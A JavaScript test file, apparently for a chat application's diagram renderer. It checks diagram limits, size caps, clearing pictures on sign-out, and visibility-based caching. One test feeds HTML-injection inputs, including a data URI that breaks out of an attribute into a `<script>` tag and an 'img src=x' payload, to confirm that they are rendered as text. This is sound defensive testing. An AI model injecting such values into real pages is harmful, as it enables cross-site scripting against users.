  const { fake, frame, show } = await begin(t, ['pie title 0', ...Array.from({ length: 32 }, (_, i) => `pie title ${i}`)].map(c => block(c)).join('\n\n'));
  await show();
  const all = blocks(frame);
  assert.deepEqual([asked(fake).length, all.filter(b => b[0] === 'picture').length], [30, 31], 'one of them stands there twice');
  assert.deepEqual(all.slice(31), [['code', 'This answer has more than 30 diagrams. Draw it'], ['code', 'This answer has more than 30 diagrams. Draw it']]);
  await frame.click('diagram-again', { key: frame.doc.querySelectorAll('.diagram')[32].dataset.key });
  assert.deepEqual([asked(fake).at(-1), blocks(frame).map(b => b[0]).slice(31)], ['pie title 31', ['code', 'picture']]);
});

test('only a picture gets into the page, and hostile code is text', async t => {
  for (const data of ['data:text/html;base64,PGI+', `data:image/png;base64,AA"><script>`, 'data:image/svg+xml;base64,PHN2Zy8+', null]) {
    const { fake, frame, show } = await begin(t, block(HOSTILE), { more: null });
    fake.data.diagram = data;
    await show();
    // It has a tag in it, so it waits for a click.
    await frame.click('diagram-again');
    assert.deepEqual([asked(fake), blocks(frame), rules(frame).length, frame.pictures.loaded.length], [[HOSTILE], [['code', 'CodeMie can’t draw this diagram.']], 0, 0]);
    assert.ok(!frame.html().includes('<img src=x'));
  }
  for (const [w, h, isFine] of [[90_000, 90_000], [4097, 10], [10, 4097], [0, 10], [4096, 4096, true]]) {
    const { frame, show } = await begin(t, block(), { more: { w, h } });
    await show();
    assert.deepEqual(blocks(frame), [isFine ? ['picture', ''] : ['code', 'This diagram is too large to draw.']], `${w} × ${h}`);
  }
});

test('another account: no diagram is left, and one that comes late isn’t shown', async t => {
  const { fake, frame, show } = await begin(t, `${block()}\n\n${block('pie')}`);
  frame.pictures.sight(el => !el.textContent.includes('pie'));
  await show();
  assert.equal(rules(frame).length, 1);
  const held = fake.hold('files.diagram');
  frame.pictures.sight(() => true);
  await settle();
  assert.deepEqual(asked(fake), [CODE, 'pie']);
  fake.person = { username: 'oskar.lind', name: 'Oskar Lind' };
  await frame.section();
  await frame.click('sign-out');
  await frame.click('sign-in');
  fake.data.chats[0].turns[0].answers[0].text = block('graph LR');
  await show();
  held.release();
  await settle();
  assert.deepEqual([asked(fake).slice(2), rules(frame).length, blocks(frame)], [['graph LR'], 1, [['picture', '']]]);
});

test('so much is kept: the oldest pictures go, but none that is in sight', async t => {
  const { fake, frame } = await begin(t, `${block('pie title a')}\n\n${block('pie title b')}`, { before: f => { f.data.chats[1].turns[0].answers[0].text = `${block('pie title c')}\n\n${block('pie title d')}`; } });
  // Each has 16 million characters.
  fake.data.diagram = frame.pictures.make('x'.repeat(12_000_000), { w: 100, h: 100 });
  await frame.show('chat', 'ch-1');
  await frame.show('chat', 'ch-2');
  assert.deepEqual([rules(frame).length, asked(fake)], [2, ['pie title a', 'pie title b', 'pie title c', 'pie title d']]);
  await frame.show('chat', 'ch-1');
  assert.deepEqual([asked(fake).slice(4), blocks(frame).map(b => b[0])], [['pie title a', 'pie title b'], ['picture', 'picture']]);
  // More than that in one chat: all stay, or they would be asked for in a circle.
  fake.data.chats[0].turns[0].answers[0].text = ['pie title a', 'pie title b', 'pie title e', 'pie title f'].map(c => block(c)).join('\n\n');
  await frame.show('chat', 'ch-2');
  await frame.show('chat', 'ch-1');
  assert.deepEqual(blocks(frame).map(b => b[0]), ['picture', 'picture', 'picture', 'picture']);
  assert.deepEqual(asked(fake).slice(6), ['pie title c', 'pie title d', 'pie title a', 'pie title b', 'pie title e', 'pie title f']);
});
test('in a long chat the pictures that were scrolled away go first, and come back when they are seen again', async t => {
  const { fake, frame, show } = await begin(t, ['pie title a', 'pie title b', 'pie title c', 'pie title d'].map(c => block(c)).join('\n\n'));
  fake.data.diagram = frame.pictures.make('x'.repeat(12_000_000), { w: 100, h: 100 });
  const see = async (...codes) => { frame.pictures.sight(el => codes.some(c => el.textContent.includes(`pie title ${c}`))); await settle(); };
  const pictures = () => blocks(frame).map(b => (b[0] === 'picture' ? 1 : 0)).join('');
  await see('a', 'b');
  await show();
  assert.equal(pictures(), '1100');
  // Both that were there from the start are in sight still, when the page is drawn anew too.
  await frame.show('chat', 'ch-2');
  await show();
  await see('b', 'c');
  assert.deepEqual([pictures(), rules(frame).length], ['0110', 2]);
  await see('c', 'd');
  assert.deepEqual([pictures(), rules(frame).length], ['0011', 2]);
  await see('a', 'b', 'c', 'd');
  assert.deepEqual([pictures(), asked(fake)], ['1111', ['pie title a', 'pie title b', 'pie title c', 'pie title d', 'pie title a', 'pie title b']], 'all in sight: none goes');
});
